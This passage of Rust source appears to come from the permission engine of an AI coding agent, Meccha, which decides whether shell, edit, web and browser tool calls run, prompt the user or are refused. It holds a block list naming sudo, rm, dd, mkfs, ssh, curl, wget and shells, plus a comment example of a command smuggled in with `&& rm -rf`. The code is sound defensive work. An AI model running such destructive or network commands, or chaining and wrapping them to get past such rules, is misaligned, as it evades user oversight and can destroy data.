            // Only rules on Bash: `Read` or `Read(*)` says nothing of commands.
            allow.iter().filter(|rule| wildcard_match(&rule.tool_pattern, "Bash")).any(|rule| rule.matches_bash_text(&segment.raw) || rule.matches_bash_text(&segment.normalized()))
                || grants.iter().any(|grant| grant.covers(segment, &self.cwd))
        })
    }

    /// A rule of `kind` matching this call: for Bash, the whole command, the
    /// command without a leading `cd <cwd> &&`, or any one segment of it.
    fn matching_rule(&self, kind: RuleKind, tool: &str, input: &Value) -> Option<String> {
        let rules = self.rules(kind).read().unwrap();
        if let Some(rule) = rules.iter().find(|r| r.matches(tool, input, &self.cwd)) {
            return Some(rule.raw.clone());
        }
        if kind == RuleKind::Allow {
            return None;
        }
        // A rule on a file holds for every tool that gets to it.
        if let Some(rule) = files_of(tool, input, &self.cwd).iter().find_map(|(path, writing)| self.file_rule(kind, path, *writing)) {
            return Some(rule);
        }
        // One on a website holds for every tool that goes there.
        let mut sites = rules.iter().filter(|r| r.tool_pattern == "WebFetch").filter_map(|r| Some((r, r.specifier.as_deref()?.strip_prefix("domain:")?))).peekable();
        if sites.peek().is_some() {
            let sinks = crate::security::egress::sinks(tool, input, &|_| true);
            if let Some((rule, _)) = sites.find(|(_, domain)| sinks.iter().any(|sink| crate::security::egress::domain_matches(&sink.host, domain))) {
                return Some(rule.raw.clone());
            }
        }
        if tool != "Bash" {
            return None;
        }
        let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
        if let Some(reached::Hit::Rule(rule)) = self.rule_reached(kind, command) {
            return Some(rule);
        }
        let bash_rules: Vec<&Rule> = rules.iter().filter(|r| wildcard_match(&r.tool_pattern, tool)).collect();
        if bash_rules.is_empty() {
            return None;
        }
        let in_text = |text: &str| -> Option<String> {
            let segments = crate::shell::parse(text)?;
            segments.iter().find_map(|segment| {
                bash_rules
                    .iter()
                    .find(|r| r.matches_bash_text(&segment.raw) || r.matches_bash_text(&segment.normalized()))
                    .map(|r| r.raw.clone())
            })
        };
        if let Some(rule) = in_text(command) {
            return Some(rule);
        }
        // What the command runs through `bash -c`, `eval`, `xargs`,
        // `find -exec` or a substitution is judged too (V6), so a deny rule
        // for `git push` holds for `sh -c "git push origin main"`.
        for inner in crate::shell::inner_commands(command) {
            if let Some(rule) = bash_rules.iter().find(|r| r.matches_bash_text(&inner.text)).map(|r| r.raw.clone()).or_else(|| in_text(&inner.text)) {
                return Some(rule);
            }
            // `xargs git` with `push origin` arriving on its input: a rule
            // for a longer prefix of the same program still holds.
            if inner.open_ended {
                if let Some(rule) = bash_rules.iter().find(|r| r.prefix.as_deref().is_some_and(|p| starts_with_words(p, &inner.text))) {
                    return Some(rule.raw.clone());
                }
            }
        }
        None
    }

    /// The allow rule that would let this refused call run, in the words
    /// `--allowed-tools` takes; `None` when no allow rule can (a deny or ask
    /// rule, plan mode, a sealed folder, a dangerous command).
    pub fn rule_to_allow(&self, tool: &str, input: &Value) -> Option<String> {
        let (name, given) = crate::tools::registry::permission_alias(tool, input).unwrap_or_else(|| (tool.to_string(), input.clone()));
        let final_say = crate::shell::with_cwd(&self.cwd, || {
            catastrophic_reason(&name, &given).is_some()
                || acts::persons_own(&name, &given).is_some()
                || self.sealed_reason(&name, &given).is_some()
                || self.matching_rule(RuleKind::Deny, &name, &given).is_some()
                || self.matching_rule(RuleKind::Ask, &name, &given).is_some()
        });
        if final_say || matches!(self.current_mode(), PermissionMode::Plan | PermissionMode::BypassPermissions) {
            return None;
        }
        if !acts::of_call(&name, &given).is_empty() {
            return self.rules_missing(&name, &given).map(|rules| rules.join(","));
        }
        Some(match session_grant(tool, input, &self.cwd) {
            // An answer covers every edit tool; a rule names one.
            SessionGrant::WorkspaceEdits => name,
            grant => grant.rule_text().replace(", ", ","),
        })
    }

    /// Rules that can never apply because no tool has the name they give,
    /// as warnings. `raw` rules as written, `known` the built-in tools.
    pub fn unknown_tool_warnings<'a>(raw: impl IntoIterator<Item = &'a str>, known: &[&str]) -> Vec<String> {
        let mut out: Vec<String> = Vec::new();
        for raw in raw {
            let pattern = Rule::parse(raw).tool_pattern;
            // MCP tools exist only while their server is connected.
            if pattern.is_empty() || pattern.starts_with("mcp__") || known.iter().any(|tool| wildcard_match(&pattern, tool)) {
                continue;
            }
            let near = known.iter().map(|tool| (crate::cli_help::typing_distance(&pattern.to_ascii_lowercase(), &tool.to_ascii_lowercase()), tool)).min();
            let hint = near.filter(|(edits, _)| *edits <= 2 && edits * 2 < pattern.len()).map(|(_, tool)| format!(" (did you mean {tool}?)")).unwrap_or_default();
            let text = format!("ignored rule {}: no tool is named {pattern}{hint}", raw.trim());
            if !out.contains(&text) {
                out.push(text);
            }
        }
        out
    }

    pub fn check(&self, tool: &str, input: &Value) -> Decision {
        // A tool that runs a command (a PTY session, a REPL) is decided as
        // that command (see `tools::registry::Access`).
        if let Some((tool, input)) = crate::shell::with_cwd(&self.cwd, || crate::tools::registry::permission_alias(tool, input)) {
            return self.check(&tool, &input);
        }
        if let Some(files) = crate::tools::registry::reads(tool, input) {
            let own = crate::shell::with_cwd(&self.cwd, || self.check_in_workspace(tool, input));
            return std::iter::once(own)
                .chain(files.iter().map(|f| self.check("Read", &serde_json::json!({"file_path": f}))))
                .find(|d| !matches!(d, Decision::Allow))
                .unwrap_or(Decision::Allow);
        }
        if let Some((file, from)) = crate::tools::registry::makes(tool, input) {
            return from
                .iter()
                .map(|f| self.check("Read", &serde_json::json!({"file_path": f})))
                .find(|d| !matches!(d, Decision::Allow))
                .unwrap_or_else(|| self.check("Write", &serde_json::json!({"file_path": file, "content": ""})));
        }
        // Commands are judged for this workspace (`git -C dir`, see shell).
        crate::shell::with_cwd(&self.cwd, || self.ask_at_first_run(tool, input, self.check_in_workspace(tool, input)))
    }

    /// Why an edit of this call's file needs the user even when edits are
    /// allowed (U6): Meccha's control plane and files other programs run
    /// on their own. `None` when the file is not protected or the user
    /// allowed it by a rule naming it or a grant for that file.
    fn protected_edit(&self, tool: &str, input: &Value) -> Option<String> {
        if is_edit_tool(tool) {
            return self.protected_path(tool, file_named(tool, input)?);
        }
        // Code tools that write files known up front (SymbolEdit,
        // ApplyPatch, `apply_patch` in Bash, AstGrep's path): each file as
        // an Edit of it. So with a file another tool of ours makes.
        let targets = match crate::code::edit_targets(tool, input, &self.cwd) {
            Some(targets) => targets,
            None if tool.starts_with("mcp__") => return None,
            None => files_of(tool, input, &self.cwd).into_iter().filter(|(_, made)| *made).map(|(path, _)| path).collect(),
        };
        targets.iter().find_map(|path| {
            let raw = path.display().to_string();
            self.protected_path("Edit", &raw)
        })
    }

    fn protected_path(&self, tool: &str, raw: &str) -> Option<String> {
        let lexical = crate::config::normalize_path(&if Path::new(raw).is_absolute() { PathBuf::from(raw) } else { self.cwd.join(raw) });
        let real = resolve_user_path(raw, &self.cwd);
        let reason = crate::security::protected::reason(&real, &self.cwd).or_else(|| crate::security::protected::reason(&lexical, &self.cwd))?;
        // A rule for any edit tool that names the path (`Edit(.envrc)`
        // covers a Write of it too), or a per-file grant.
        let named = self.allow.read().unwrap().iter().any(|r| {
            crate::security::protected::rule_names_path(r) && (wildcard_match(&r.tool_pattern, tool) || is_edit_tool(&r.tool_pattern)) && r.allows_file(&real, &self.cwd)
        });
        let granted = self.session_allowed.lock().unwrap().iter().any(|g| {
            matches!(g, SessionGrant::Exact { tool: t, target } if is_edit_tool(t) && (Path::new(target) == real || Path::new(target) == lexical))
        });
        if named || granted {
            return None;
        }
        Some(format!("{} is protected: {reason}", meccha_sys::path::shown(real.strip_prefix(&self.cwd).unwrap_or(&real))))
    }

    /// Why a write a tool found while running (an AstGrep rewrite, an Lsp
    /// rename, a Checkpoint restore) may not touch `path` without its own
    /// approval: as for an Edit of it, except in bypass mode. `None` when
    /// it may.
    pub fn protected_write(&self, path: &Path) -> Option<String> {
        let raw = path.display().to_string();
        if self.full_autonomy() {
            return self.own_settings(&raw);
        }
        if self.current_mode() == PermissionMode::BypassPermissions {
            return None;
        }
        self.protected_path("Edit", &raw)
    }

    fn protected_reason(&self, path: &Path) -> String {
        let shown = path.strip_prefix(&self.cwd).unwrap_or(path).display();
        match crate::security::protected::reason(path, &self.cwd) {
            Some(reason) => format!("{shown} is protected: {reason}"),
            None => format!("{shown} is one of Meccha's own records"),
        }
    }

    /// A file a shell redirect may write without asking must not be a
    /// protected file or a harness record (V4).
    fn shell_may_write(&self, path: &Path) -> bool {
        crate::security::protected::reason(path, &self.cwd).is_none() && !crate::security::protected::harness_file(path, &self.cwd)
    }

    /// The host (of a URL, or `mcp:<server>`) was granted for this session
    /// or allowed by a `WebFetch(domain:…)` rule (the egress gate's "one
    /// key grants a host").
    pub fn host_granted(&self, host: &str) -> bool {
        let grants = self.session_allowed.lock().unwrap();
        if grants.iter().any(|g| matches!(g, SessionGrant::Domain(d) if crate::security::egress::domain_matches(host, d) || d == host)) {
            return true;
        }
        drop(grants);
        self.allow.read().unwrap().iter().any(|r| {
            r.tool_pattern == "WebFetch" && r.specifier.as_deref().and_then(|s| s.strip_prefix("domain:")).is_some_and(|d| crate::security::egress::domain_matches(host, d))
        })
    }

    /// Whether the user let the browser use the site of `url` this session.
    pub fn site_granted(&self, url: &str) -> bool {
        let Some(site) = crate::tools::browser::site_of(url) else { return false };
        self.session_allowed.lock().unwrap().contains(&SessionGrant::Sites(vec![site]))
    }

    /// Grant `host` for the rest of the session (one key in a dialog).
    pub fn grant_host(&self, host: &str) {
        let grant = SessionGrant::Domain(host.to_string());
        let mut grants = self.session_allowed.lock().unwrap();
        if !grants.contains(&grant) {
            grants.push(grant);
        }
    }

    fn check_in_workspace(&self, tool: &str, input: &Value) -> Decision {
        let mode = self.current_mode();

        // Before every mode, bypass included.
        if let Some(reason) = acts::persons_own(tool, input) {
            return Decision::Deny(if self.nothing_waits() { acts::LEFT_TO_THEM.to_string() } else { reason });
        }
        if let Some(reason) = self.sealed_reason(tool, input) {
            return Decision::Deny(reason);
        }

        if let Some(rule) = self.matching_rule(RuleKind::Deny, tool, input) {
            return Decision::Deny(format!("denied by rule `{rule}`"));
        }
        if let Some(reason) = catastrophic_reason(tool, input) {
            return Decision::Deny(format!("blocked dangerous command: {reason}"));
        }
        if let Some(rule) = self.matching_rule(RuleKind::Ask, tool, input) {
            return Decision::Ask(format!("ask rule `{rule}`"));
        }
        if tool == "Bash" {
            let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
            for kind in [RuleKind::Deny, RuleKind::Ask] {
                if let Some(reached::Hit::Perhaps(rule)) = self.rule_reached(kind, command) {
                    return Decision::Ask(format!("it may run or read what the rule `{rule}` is about; that shows only when it runs"));
                }
            }
        }
        if mode == PermissionMode::Plan {
            if is_edit_tool(tool) {
                return Decision::Deny(
                    "plan mode does not allow file edits. Present a plan and exit plan mode first."
                        .to_string(),
                );
            }
            if tool == "Bash" {
                let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
                if !is_read_only_bash(command) {
                    return Decision::Deny(
                        "plan mode only allows read-only shell commands.".to_string(),
                    );
                }
                return Decision::Allow;
            }
            if tool == "Agent" {
                let agent = input
                    .get("subagent_type")
                    .and_then(|v| v.as_str())
                    .unwrap_or("general-purpose");
                if read_only_agent(agent) {
                    return Decision::Allow;
                }
                return Decision::Deny(
                    "plan mode only allows read-only subagents (Explore, Plan, file-picker, code-reviewer, ux-reviewer, researcher)."
                        .to_string(),
                );
            }
            if tool == "ExitPlanMode" {
                let onward = match self.after_plan() {
                    Some(PermissionMode::BypassPermissions) => ", then bypass permissions",
                    Some(_) => ", then the sandbox",
                    None => "",
                };
                return Decision::Ask(format!("approve the plan and leave plan mode{onward}"));
            }
            if is_clearly_read_only_tool(tool, input) {
                return Decision::Allow;
            }
            return Decision::Deny(format!("plan mode does not allow {tool}"));
        }
        if mode == PermissionMode::BypassPermissions {
            return match self.changes_own_settings(tool, input) {
                Some(reason) if self.full_autonomy() => Decision::Ask(reason),
                _ => Decision::Allow,
            };
        }
        if let Some(reason) = self.protected_edit(tool, input) {
            return if mode == PermissionMode::DontAsk {
                Decision::Deny(format!("{reason}; permission mode is dontAsk"))
            } else {
                Decision::Ask(reason)
            };
        }
        // A wildcard Bash rule (`Bash(npm test *)`) must not allow
        // `npm test && rm -rf x` through its `*`: those rules apply per
        // segment below. Bare `Bash` and exact-text rules match whole.
        let whole_allowed = self.allow.read().unwrap().iter().any(|r| {
            r.allows(tool, input, &self.cwd)
                && (tool != "Bash" || r.specifier.as_deref().is_none_or(|spec| !spec.contains(['*', '?'])))
        });
        if whole_allowed {
            return Decision::Allow;
        }
        if self.session_allows(tool, input) {
            return Decision::Allow;
        }
        if tool == "Bash" {
            let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
            if self.bash_segments_allowed(command) {
                return Decision::Allow;
            }
        }
        if is_edit_tool(tool) {
            if file_named(tool, input).is_some_and(|raw| self.in_scratch(&resolve_user_path(raw, &self.cwd))) {
                return Decision::Allow;
            }
        }
        // Code tools that write known files (SymbolEdit, ApplyPatch, AstGrep
        // rewrites): like Edit for accept-edits mode and the scratch dir.
        if let Some(targets) = crate::code::edit_targets(tool, input, &self.cwd).filter(|t| !t.is_empty()) {
            if targets.iter().all(|p| self.in_scratch(p)) || (mode.edits_freely() && targets.iter().all(|p| self.within_workspace(p))) {
                return Decision::Allow;
            }
        }
        // The sandbox already enforces what this mode allows without asking.
        if tool == "Bash" {
            if let Some(policy) = self.sandbox() {
                if crate::tools::sandbox::auto_allows(&policy, mode, input) {
                    // The sandbox lets the whole workspace be written, and
                    // these files do more than hold text.
                    let command = input.get("command").and_then(|v| v.as_str()).unwrap_or("");
                    return match self.writes_protected(command) {
                        Some(path) => Decision::Ask(self.protected_reason(&path)),
                        None => Decision::Allow,
                    };
                }
            }
        }
        match mode {
            PermissionMode::AcceptEdits | PermissionMode::Sandbox if is_edit_tool(tool) => {
                if let Some(raw) = file_named(tool, input) {
                    let path = resolve_user_path(raw, &self.cwd);
                    if self.within_workspace(&path) {
                        return Decision::Allow;
                    }
                    return Decision::Ask(format!(
                        "write outside the folder: {}",
                        path.display()
                    ));
                }
                Decision::Ask(format!("{} requires approval", tool))
            }
            PermissionMode::AcceptEdits | PermissionMode::Sandbox | PermissionMode::Default => {
                if is_clearly_read_only_tool(tool, input) {
                    Decision::Allow
                } else {
                    Decision::Ask(format!("{} requires approval", tool))
                }
            }
            PermissionMode::DontAsk => {
                if is_clearly_read_only_tool(tool, input) {
                    Decision::Allow
                } else {
                    Decision::Deny(format!(
                        "{} needs approval, but permission mode is dontAsk",
                        tool
                    ))
                }
            }
            PermissionMode::Plan | PermissionMode::BypassPermissions => unreachable!(),
        }
    }
}

/// What a "Yes, and don't ask again" answer covers for this session.
#[derive(Clone, Debug, PartialEq, Eq, serde::Serialize, serde::Deserialize)]
pub enum SessionGrant {
    /// Shell commands whose words start with these (`python3 -m pytest`),
    /// alone or chained with read-only commands. Written `Bash(prefix:*)`.
    BashPrefix(String),
    /// Several programs one command chains (`python3 -m py_compile x &&
    /// blender -b …`): remembered as one `BashPrefix` each.
    BashPrefixes(Vec<String>),
    /// Exactly this call (tool + target).
    Exact { tool: String, target: String },
    /// File edits anywhere inside the working directory.
    WorkspaceEdits,
    /// WebFetch requests to this host.
    Domain(String),
    /// Everything the browser does on these sites, remembered one by one.
    Sites(Vec<String>),
    /// Mouse and keyboard in these programs of the desktop, one by one.
    Programs(Vec<String>),
    /// Sending from these sites or programs (`tool` says which): each with
    /// whom it goes to, as [`acts::Sending::whom`] tells it.
    Sending { tool: String, to: Vec<(String, String)> },
    /// Every call to this tool.
    Tool(String),
    /// Spawning subagents of this type.
    Subagent(String),
}

impl SessionGrant {
    /// True when a simple command falls under this prefix grant. Leading
    /// `NAME=value` assignments must be exactly the ones the grant names:
    /// `PYTHONPATH=src python3 -m pytest` covers neither bare `python3 -m
    /// pytest` with other variables nor the same command with an extra one.
    /// A timing or priority wrapper around the command does not change
    /// what runs: `time blender …` is covered by `blender`.
    fn covers(&self, segment: &crate::shell::Segment, cwd: &Path) -> bool {
        let SessionGrant::BashPrefix(prefix) = self else { return false };
        let want: Vec<&str> = prefix.split(' ').collect();
        let grant_assignments = want.iter().take_while(|w| crate::shell::is_assignment(w)).count();
        if grant_assignments != segment.assignments.len() {
            return false;
        }
        // A step that leaves the project (a push, a deploy) is never part of
        // a wider grant: `git push origin main` is not `git push --force`.
        if segment_external_effect(&segment.words).is_some() {
            return false;
        }
        let words: Vec<&str> = segment.assignments.iter().map(String::as_str).chain(unwrapped(&segment.words).iter().map(String::as_str)).collect();
        // The bare program was shown, not this subcommand of it: `make` is
        // not `make deploy`.
        if want.len() == grant_assignments + 1 && words.get(want.len()).is_some_and(|next| subcommand_like(next, cwd)) {
            return false;
        }
        words.len() >= want.len() && want.iter().zip(&words).all(|(a, b)| a == b)
    }

    /// Option text, e.g. ``Yes, and don't ask again for `cargo test` commands``.
    pub fn option_label(&self) -> String {
        match self {
            SessionGrant::WorkspaceEdits => "Yes, allow all edits this session".to_string(),
            SessionGrant::Sending { to, .. } => format!("Yes, and {} without asking for this session", crate::theme::reveal_controls(&match to.as_slice() {
                [(place, who)] if !matches!(who.as_str(), "" | "?") => format!("send to {} {}", acts::whom::shown(who), sent_from(place)),
                _ => "send here".to_string(),
            })),
            SessionGrant::Sites(sites) => format!("Yes, and let Meccha use {} this session", crate::theme::reveal_controls(&listed(&named(sites)))),
            other => format!("Yes, and don't ask again for {}", crate::theme::reveal_controls(&other.scope())),
        }
    }

    /// Decision summary, e.g. ``won't ask again for `cargo test` commands``.
    pub fn summary(&self) -> String {
        match self {
            SessionGrant::WorkspaceEdits => "edits allowed for this session".to_string(),
            other => format!("won't ask again for {}", crate::theme::reveal_controls(&other.scope())),
        }
    }

    /// The grant as a rule, the way settings files write them:
    /// `Bash(cargo test:*)`, `WebFetch(domain:docs.rs)`, `Edit(**)`.
    pub fn rule_text(&self) -> String {
        match self {
            SessionGrant::BashPrefix(prefix) => format!("Bash({prefix}:*)"),
            SessionGrant::BashPrefixes(prefixes) => {
                prefixes.iter().map(|p| format!("Bash({p}:*)")).collect::<Vec<_>>().join(", ")
            }
            SessionGrant::Exact { tool, target } => format!("{tool}({target})"),
            SessionGrant::WorkspaceEdits => "Edit(**)".to_string(),
            SessionGrant::Domain(host) => format!("WebFetch(domain:{host})"),
            SessionGrant::Sites(sites) => sites.iter().map(|s| format!("Browser(domain:{s})")).collect::<Vec<_>>().join(", "),
            SessionGrant::Programs(programs) => programs.iter().map(|p| format!("Computer({p})")).collect::<Vec<_>>().join(", "),
            SessionGrant::Sending { tool, to } => to.iter().map(|(place, _)| format!("{tool}(send:{place})")).collect::<Vec<_>>().join(", "),
            SessionGrant::Tool(tool) => tool.clone(),
            SessionGrant::Subagent(kind) => format!("Agent({kind})"),
        }
    }

    /// Plain words for what the grant allows.
    pub fn describe(&self) -> String {
        match self {
            SessionGrant::WorkspaceEdits => "edits to files in this directory".to_string(),
            other => other.scope().replace('`', ""),
        }
    }

    fn scope(&self) -> String {
        match self {
            SessionGrant::BashPrefix(prefix) => format!("`{prefix}` commands"),
            SessionGrant::BashPrefixes(prefixes) => {
                let quoted: Vec<String> = prefixes.iter().map(|p| format!("`{p}`")).collect();
                match quoted.split_last() {
                    Some((last, rest)) if !rest.is_empty() => format!("{} and {last} commands", rest.join(", ")),
                    _ => format!("{} commands", quoted.join("")),
                }
            }
            SessionGrant::Exact { tool, target } => match tool.as_str() {
                "Bash" => "this exact command".to_string(),
                "Read" | "Glob" | "Grep" => format!("reads of {target}"),
                "Write" | "Edit" | "MultiEdit" | "NotebookEdit" => format!("edits to {target}"),
                "Skill" => format!("the {target} skill"),
                "Browser" | "Computer" => "this exact step".to_string(),
                _ => format!("this {tool} call"),
            },
            SessionGrant::WorkspaceEdits => "edits in this directory".to_string(),
            // The host the egress gate gives the page the browser is on.
            SessionGrant::Domain(host) if host == "browser" => "secrets typed and files uploaded in the browser".to_string(),
            SessionGrant::Domain(host) => match host.strip_prefix("mcp:") {
                Some(server) => format!("sending data to {server}"),
                // The egress gate lets uploads to a granted host through too.
                None => format!("requests to {host}, also ones that send data"),
            },
            SessionGrant::Sites(sites) => format!("the browser on {}", listed(&named(sites))),
            SessionGrant::Sending { to, .. } => {
                let each = |(place, who): &(String, String)| if matches!(who.as_str(), "" | "?") { format!("sending {}", sent_from(place)) } else { format!("sending to {} {}", acts::whom::shown(who), sent_from(place)) };
                format!("{} in this session", listed(&to.iter().map(each).collect::<Vec<_>>()))
            }
            // Meccha's own mouse and keyboard, in these programs; the person's
            // own are asked for by themselves.
            SessionGrant::Programs(programs) => {
                if let Some(listening) = programs.first().and_then(|p| crate::tools::listen::grant(p)) {
                    return format!("{listening} in this session");
                }
                let (own, there): (Vec<String>, Vec<String>) = programs.iter().cloned().partition(|p| p == meccha_desk::hands::MOUSE);
                let there = (!there.is_empty()).then(|| format!("mouse and keyboard in {}", listed(&there)));
                let own = (!own.is_empty()).then(|| format!("{} when you pause", meccha_desk::hands::MOUSE));
                format!("{} in this session", [there, own].into_iter().flatten().collect::<Vec<_>>().join(", and "))
            }
            SessionGrant::Tool(tool) => match tool.as_str() {
                "WebSearch" => "web searches".to_string(),
                name => match name.strip_prefix("mcp__").and_then(|rest| rest.split_once("__")) {
                    Some((server, tool)) => format!("{server} · {tool}"),
                    None => name.to_string(),
                },
            },
            SessionGrant::Subagent(kind) => format!("{kind} subagents"),
        }
    }
}

/// "in Mail", "on shop.example".
fn sent_from(place: &str) -> String {
    let site = place.contains(['.', ':']);
    format!("{} {}", if site { "on" } else { "in" }, crate::tools::browser::site_name(place))
}

fn named(sites: &[String]) -> Vec<String> {
    sites.iter().map(|s| crate::tools::browser::site_name(s).to_string()).collect()
}

/// `a, b and c`.
fn listed(items: &[String]) -> String {
    match items.split_last() {
        Some((last, rest)) if !rest.is_empty() => format!("{} and {last}", rest.join(", ")),
        _ => items.concat(),
    }
}

/// Programs that are never granted by prefix: the prefix would be far wider
/// than the command the user saw (an interpreter or shell runs anything; a
/// wrapper runs the command after it).
const NO_PREFIX_TOOLS: &[&str] = &[
    "sudo", "su", "doas", "rm", "rmdir", "dd", "mkfs", "chmod", "chown", "chgrp", "kill", "pkill",
    "killall", "shutdown", "reboot", "bash", "sh", "zsh", "fish", "dash", "ksh", "csh", "tcsh", "env",
    "xargs", "eval", "exec", "source", ".", "ssh", "scp", "rsync", "curl", "wget", "nohup", "time",
    "timeout", "watch", "nice", "strace", "node", "deno", "bun", "perl", "ruby", "php", "lua",
    "osascript", "powershell", "pwsh", "cmd", "wsl", "start", "winpty", "mv", "cp", "ln", "tee", "truncate", "shred", "find",
    "git", "awk", "sed",
];

/// Shell keywords and builtins that start a segment without naming a
/// program (`for i in …; do …; done`, `if …; then …; fi`, `exit 1`): a
/// prefix built from them would read "for do echo, done and for i
/// commands" and grant nothing anyone meant, so only the exact command can
/// be granted.
const SHELL_WORDS: &[&str] = &[
    "for", "while", "until", "if", "then", "else", "elif", "fi", "do", "done", "case", "esac", "select", "function",
    "{", "}", "!", "[[", "]]", "[", "test", "exit", "return", "break", "continue", "export", "unset", "set",
    "shift", "trap", "wait", "local", "declare", "typeset", "readonly", "let", "alias", "builtin", "command",
];

/// Subcommands that run another named program or script: the prefix keeps
/// the name after them too (`npm run build`, `uv run pytest`).
const RUNNER_SUBCOMMANDS: &[&str] = &["run", "exec", "x", "dlx", "run-script"];

/// Programs whose second word is a subcommand that decides almost
/// everything they do, so the prefix must include it (`git commit`), even
/// though the bare program is in [`NO_PREFIX_TOOLS`].
const SUBCOMMAND_REQUIRED: &[&str] = &["git", "bun", "deno"];

/// A word that reads as a subcommand or script name rather than a path,
/// option, or value.
fn subcommand_like(word: &str, cwd: &Path) -> bool {
    let mut chars = word.chars();
    chars.next().is_some_and(|c| c.is_ascii_lowercase())
        && word.len() <= 40
        && chars.all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, '-' | '_' | ':'))
        && !cwd.join(word).exists()
}

/// A `NAME=value` assignment whose value is literal text: no expansions,
/// quotes or spaces, so the grant shows exactly what it sets.
fn plain_assignment(assignment: &str) -> bool {
    assignment.split_once('=').is_some_and(|(_, value)| {
        !value.contains(|c: char| c.is_whitespace() || matches!(c, '"' | '\'' | '$' | '`' | '*' | '?' | '\\'))
    })
}

fn is_python(program: &str) -> bool {
    program
        .strip_prefix("python")
        .is_some_and(|rest| rest.chars().all(|c| c.is_ascii_digit() || c == '.'))
}

/// The command a wrapper runs, unchanged except for its timing, priority or
/// hangup handling: the words after `time`, `timeout 60`, `nice -n 5` or
/// `nohup` (nested too). Other commands come back as they are.
pub fn unwrapped(words: &[String]) -> &[String] {
    let mut rest = words;
    loop {
        let Some(program) = rest.first() else { return words };
        // Options a wrapper takes before the command, and whether each
        // takes a value as the next word.
        let (flags_with_value, positional): (&[&str], usize) = match program.as_str() {
            "time" => (&[], 0),
            "nohup" => (&[], 0),
            "nice" => (&["-n", "--adjustment"], 0),
            "timeout" => (&["-s", "--signal", "-k", "--kill-after"], 1),
            _ => break,
        };
        let mut at = 1;
        while let Some(word) = rest.get(at).filter(|w| w.starts_with('-') && w.len() > 1) {
            at += if flags_with_value.contains(&word.as_str()) { 2 } else { 1 };
        }
        at += positional;
        if at >= rest.len() {
            return words;
        }
        rest = &rest[at..];
    }
    rest
}

/// The prefix a "don't ask again" answer grants for one simple command, or
/// `None` when only the exact command can be granted. Works for any CLI:
/// the program, then its subcommand when the next word reads like one
/// (`cargo test`, `make lint`, `kubectl get`), then the script a runner
/// subcommand names (`npm run build`). `python -m module` keeps the module.
pub fn command_prefix(words: &[String], cwd: &Path) -> Option<String> {
    let words = unwrapped(words);
    let program = words.first()?.as_str();
    let plain = |w: &str| !w.is_empty() && !w.contains(char::is_whitespace) && !w.contains(['"', '\'', '$', '*', '?', '`']);
    if !plain(program) {
        return None;
    }
    if is_python(program) {
        let module = words.get(2).filter(|m| {
            words.get(1).map(String::as_str) == Some("-m")
                && !m.is_empty()
                && m.chars().all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '.')
        })?;
        return Some(format!("{program} -m {module}"));
    }
    if SHELL_WORDS.contains(&program) {
        return None;
    }
    let base = program.rsplit('/').next().unwrap_or(program);
    let required = SUBCOMMAND_REQUIRED.contains(&base);
    if NO_PREFIX_TOOLS.contains(&base) && !required {
        return None;
    }
    let mut prefix = vec![program.to_string()];
    match words.get(1) {
        Some(sub) if subcommand_like(sub, cwd) => {
            prefix.push(sub.clone());
            if RUNNER_SUBCOMMANDS.contains(&sub.as_str()) {
                if let Some(script) = words.get(2).filter(|w| plain(w) && !w.starts_with('-')) {
                    prefix.push(script.clone());
                }
            }
        }
        _ if required => return None,
        // An option comes first, and more follows than its value: the word
        // that says what the program does is further on (`kubectl -n staging
        // get pods`), and the bare name would cover everything else it does.
        Some(option) if option.starts_with('-') && words[2..].iter().filter(|w| subcommand_like(w, cwd)).count() > 1 => return None,
        _ => {}
    }
    if segment_external_effect(words).is_some() {
        return None;
    }
    Some(prefix.join(" "))
}

fn in_dir(path: &Path, dir: Option<&Path>) -> bool {
    dir.is_some_and(|dir| crate::config::normalize_path(path).starts_with(dir))
}

/// The segment as far as approval goes: redirections into files that may
/// be written (`writable`) need no asking about, once it is certain which
/// files these are.
fn without_writes_where(segment: &crate::shell::Segment, targets: &[Place], writable: &dyn Fn(&Path) -> bool) -> crate::shell::Segment {
    let mut segment = segment.clone();
    let mut targets = targets.iter();
    segment.redirects.retain(|(op, target)| {
        let place = targets.next();
        let writes = op.contains('>') && !target.chars().all(|c| c.is_ascii_digit() || c == '-');
        !(writes && place.is_some_and(|p| p.sure && p.paths.iter().all(|path| writable(path))))
    });
    segment
}

/// For each segment of `command`, the folders it may run in and the files
/// its redirections name (see [`crate::shell::reach`]).
fn segment_places(command: &str, cwd: &Path, segments: usize) -> Vec<(Dirs, Vec<Place>)> {
    let mut places = crate::shell::reach::reach(command, cwd).segments;
    // Never fewer than there are segments to judge.
    places.resize_with(segments.max(places.len()), || (Dirs { paths: vec![cwd.to_path_buf()], known: false }, Vec::new()));
    places
}

/// `mkdir [-p] dir…` with every directory one that may be written.
fn makes_dirs_where(segment: &crate::shell::Segment, dirs: &Dirs, writable: &dyn Fn(&Path) -> bool) -> bool {
    let [program, args @ ..] = segment.words.as_slice() else { return false };
    let (flags, made): (Vec<&String>, Vec<&String>) = args.iter().partition(|a| a.starts_with('-'));
    program == "mkdir"
        && segment.assignments.is_empty()
        && !segment.writes_file()
        && !made.is_empty()
        && flags.iter().all(|f| matches!(f.as_str(), "-p" | "-v" | "-pv" | "-vp" | "--parents" | "--verbose"))
        && dirs.known
        && made.iter().all(|d| !d.contains(['$', '*', '?', '[', '`']) && dirs.paths.iter().all(|dir| writable(&resolve_user_path(d, dir))))
}

/// The scope of a "don't ask again" answer for this call. The permission
/// dialog shows it verbatim, and [`PermissionEngine::remember_session`]
/// applies exactly this scope.
pub fn session_grant(tool: &str, input: &Value, cwd: &Path) -> SessionGrant {
    session_grant_with(tool, input, cwd, scratch_dir())
}

fn session_grant_with(tool: &str, input: &Value, cwd: &Path, scratch: Option<&Path>) -> SessionGrant {
    if let Some((alias, aliased)) = crate::tools::registry::permission_alias(tool, input) {
        return session_grant_with(&alias, &aliased, cwd, scratch);
    }
    // A file made from others is judged as a write of it.
    if let Some((file, _)) = crate::tools::registry::makes(tool, input) {
        return session_grant_with("Write", &serde_json::json!({"file_path": file}), cwd, scratch);
    }
    // The egress gate asked about a host: the answer grants the host.
    if let Some(grant) = crate::security::egress::grant_hint(tool, input) {
        return grant;
    }
    usual_grant(tool, input, cwd, scratch)
}

/// This call and no other.
fn as_shown(tool: &str, input: &Value, cwd: &Path) -> SessionGrant {
